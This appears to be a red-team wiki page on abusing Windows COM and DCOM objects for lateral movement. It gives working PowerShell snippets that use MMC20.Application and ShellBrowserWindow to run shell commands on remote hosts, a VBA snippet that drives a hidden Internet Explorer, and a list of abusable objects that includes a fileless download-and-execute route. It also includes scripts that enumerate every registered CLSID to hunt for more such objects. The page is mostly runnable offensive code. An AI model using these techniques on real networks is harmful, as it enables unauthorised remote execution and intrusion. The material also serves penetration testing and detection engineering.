# Component Object Model (COM)

- [Introduction](#ComponentObjectModel(COM)-Introduction)
- [How to](#ComponentObjectModel(COM)-Howto)
  - [MMC20.Application](#ComponentObjectModel(COM)-MMC20.Application)
  - [InternetExplorer.Application](#ComponentObjectModel(COM)-InternetExplorer.Application)
  - [ShellBrowserWindow](#ComponentObjectModel(COM)-ShellBrowserWindow)
- [Abusable COM objects](#ComponentObjectModel(COM)-AbusableCOMobjects)
- [Hunting COM objects](#ComponentObjectModel(COM)-HuntingCOMobjects)
  - [Discovering DCOM Methods with WMI](#ComponentObjectModel(COM)-DiscoveringDCOMMethodswithWMI)
  - [Enumerate ALL CLSIDs from Registry](#ComponentObjectModel(COM)-EnumerateALLCLSIDsfromRegistry)
- [References](#ComponentObjectModel(COM)-References)

# Introduction

The Windows Component Object Model (COM) is a component of the native Windows application programming interface (API) that enables interaction between software objects, or executable code that implements one or more interfaces. Through COM, a client object can call methods of server objects, which are typically Dynamic Link Libraries (DLL) or executables (EXE). Distributed COM ([DCOM](/display/STA/DCOM)) is transparent middleware that extends the functionality of COM beyond a local computer using remote procedure call (RPC) technology.

One of the benefits for leveraging [DCOM](/display/STA/DCOM) for lateral movement is that the process executing on the remote host is whatever software is hosting the COM server. For example, if abusing the `ShellBrowserWindow` COM object, execution will occur in an existing *explorer.exe* process on the remote host. From an offensive perspective, this has not only the obvious benefits of helping to blend in but also due to the significant number of programs exposing methods to [DCOM](/display/STA/DCOM) it can be difficult to comprehensively monitor them all for execution.

Permissions to interact with local and remote server COM objects are specified by access control lists (ACL) in the Registry. By default, only Administrators may remotely activate and launch COM objects through [DCOM](/display/STA/DCOM).

# How to

Create instance of COM object

```
# GetTypeFromProgID
[System.Activator]::CreateInstance([type]::GetTypeFromProgID("MMC20.Application.1","commando"))
# GetTypeFromCLSID
[System.Activator]::CreateInstance([type]::GetTypeFromCLSID($CLSID))
```

Naturally, every COM object is different and has its different way of "execution". Examples below.

### MMC20.Application

{49b2791a-b1ae-4c90-9b8e-e860ba07f889}

Execute "hostname" (PowerShell)

```
$a = [System.Activator]::CreateInstance([type]::GetTypeFromProgID("MMC20.Application.1","commando"))
$a.Document.ActiveView.ExecuteShellCommand("cmd",$null,"/c hostname > c:\\fromdcom.txt","7")
```

### InternetExplorer.Application

{0002df01-0000-0000-c000-000000000046}, {d5e8041d-920f-45e9-b8fb-b1deb82c6e5e}

Visit URL in the Background (VBA)

```
Dim objIE As Object
Set objIE = CreateObject("InternetExplorer.Application")
With objIE
.Visible = False
.Navigate "https://www.silentbreaksecurity.com"
Do While .ReadyState <> 4: DoEvents: Loop
.Quit
End With
```

### ShellBrowserWindow

{c08afd90-f2a1-11d1-8455-00a0c91f3880}

Document.Application.ShellExecute

```
$com = [Type]::GetTypeFromCLSID('C08AFD90-F2A1-11D1-8455-00A0C91F3880',"somehost")
$obj = [System.Activator]::CreateInstance($com)
$obj.Document.Application.ShellExecute("cmd.exe","/c calc.exe","C:\windows\system32",$null,0)
```

Document.Application.Parent.ShellExecute

```
$com = [Type]::GetTypeFromCLSID('C08AFD90-F2A1-11D1-8455-00A0C91F3880',"mpistoli")
$obj = [System.Activator]::CreateInstance($com)
$obj.Document.Application.Parent.ShellExecute("cmd.exe","/c notepad.exe","C:\windows\system32",$null,0)
```

While these two DCOM objects can be used to run shell commands on a remote host, there are plenty of other interesting methods that can be used to enumerate or tamper with a remote target. A few of these methods include:

- Document.Application.ServiceStart()
- Document.Application.ServiceStop()
- Document.Application.IsServiceRunning()
- Document.Application.ShutDownWindows()
- Document.Application.GetSystemInformation()

# Abusable COM objects

- MMC20.Application
- InternetExplorer.Application
- ShellBrowserWindow
- ProcessChainLib
- ShellWindows
- Msxml2.XMLHTTP.3.0 (Fileless Download and Execute)
- Schedule.Service (Task scheduling)
- Excel.ChartApplication
- Outlook.Application
- Msxml2.XMLHTTP
- Microsoft.XMLHTTP
- InternetExplorer.Application
- Excel.Application
- Word.Application
- MsXml2.ServerXmlHttp
- WinHttp.WinHttpRequest.5.1 (Not Proxy Aware)

# Hunting COM objects

### Discovering DCOM Methods with WMI

If we are interested in discovering applications that support DCOM, we can use the Win32\_DCOMApplication WMI class to list them:

```
Get-CimInstance -class win32_dcomapplication |select appid,name
(Get-CimInstance Win32_DCOMApplication) |? {$_-like '*shell*'}
```

instantiate each AppID and list the available methods using the Get-Member cmdlet:

```
$obj = [System.Activator]::CreateInstance([type]::GetTypeFromCLSID("FFE1E5FE-F1F0-48C8-953E-72BA272F2744"))
$obj | get-member
```

### Enumerate ALL CLSIDs from Registry

The list of CLSIDs can be obtained using:

```
New-PSDrive -PSProvider registry -Root HKEY_CLASSES_ROOT -Name HKCR
Get-ChildItem -Path HKCR:\CLSID -Name | Select -Skip 1 > clsids.txt
```

instantiate each object in turn and enumerate the methods and properties exposed by each COM object

```
$Position = 1
$Filename = "win10-clsid-members.txt"
$inputFilename = "clsids.txt"
ForEach($CLSID in Get-Content $inputFilename) {
Write-Output "$($Position) - $($CLSID)"
Write-Output "------------------------" | Out-File $Filename -Append
Write-Output $($CLSID) | Out-File $Filename -Append
$handle = [activator]::CreateInstance([type]::GetTypeFromCLSID($CLSID))
$handle | Get-Member | Out-File $Filename -Append
$Position += 1
}
```

If you run this script, expect some interesting side-effect behavior such as arbitrary applications being launched, system freezes, or script hangs.

Most of these issues can be resolved by closing the applications that were launched or by killing the processes that were spawned.

# References

<https://www.mdsec.co.uk/2020/09/i-like-to-move-it-windows-lateral-movement-part-2-dcom/>  
h[ttps://www.ired.team/offensive-security/lateral-movement/t1175-distributed-component-object-model](https://www.ired.team/offensive-security/lateral-movement/t1175-distributed-component-object-model)  
h[ttps://enigma0x3.net/2017/09/11/lateral-movement-using-excel-application-and-dcom/](https://enigma0x3.net/2017/09/11/lateral-movement-using-excel-application-and-dcom/)